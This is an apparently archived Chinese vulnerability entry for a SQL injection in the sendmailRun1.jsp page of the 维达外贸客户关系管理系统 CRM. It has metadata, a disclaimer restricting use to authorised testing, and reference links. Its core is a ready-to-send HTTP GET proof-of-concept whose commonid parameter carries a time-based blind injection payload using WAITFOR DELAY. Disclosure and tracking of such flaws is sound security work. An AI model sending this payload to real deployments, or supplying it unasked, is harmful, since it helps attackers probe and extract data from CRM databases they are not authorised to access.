---
title: 维达外贸客户关系管理系统 sendmailRun1.jsp SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 维达外贸客户关系管理系统
published: '2025-11-11'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1988146415595032576
biupoc_url: https://poc.biu.life/ti/rjALH-uaw9sAgYSDuW_lOZd5EAfDEe-09fY-PmM2Zjkc_BOZK7nxLBVzkR148dCeDXNbnQ7-sUu5t-St0VhI--MLB3JPFdtxq6m0dqkP44tOoGwfbglvEclan6cAOPYd
references:
- https://www.wlaqsys.com/archives/12629
- https://www.wlaqsys.com/archives/12613
- https://www.wlaqsys.com/archives/category/web1/page/8
- https://ddpoc.com/news.html
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB
---

# 维达外贸客户关系管理系统 sendmailRun1.jsp SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rjALH-uaw9sAgYSDuW_lOZd5EAfDEe-09fY-PmM2Zjkc_BOZK7nxLBVzkR148dCeDXNbnQ7-sUu5t-St0VhI--MLB3JPFdtxq6m0dqkP44tOoGwfbglvEclan6cAOPYd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：维达外贸客户关系管理系统
- **收录日期**：2025-11-11
- **PoC 状态**：Public

## 描述

维达外贸客户关系管理系统 sendmailRun1.jsp SQL注入漏洞

## PoC

```http
GET /wap/common/sendmailRun1.jsp?commonid=1%27%3BWAITFOR+DELAY+%270%3A0%3A8%27--%2Bq HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,/;q=0.8
Accept-Language: en-US,en;q=0.5
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

独立文件：[`pocs/2025/2025_维达外贸客户关系管理系统-sendmailrun1-jsp-sql注入漏洞.http`](../../pocs/2025/2025_维达外贸客户关系管理系统-sendmailrun1-jsp-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1988146415595032576
- https://www.wlaqsys.com/archives/12629
- https://www.wlaqsys.com/archives/12613
- https://www.wlaqsys.com/archives/category/web1/page/8
- https://ddpoc.com/news.html
- https://www.gm7.org/archives/32778
- https://cn-sec.com/archives/tag/%E5%AE%A2%E6%88%B7%E5%85%B3%E7%B3%BB
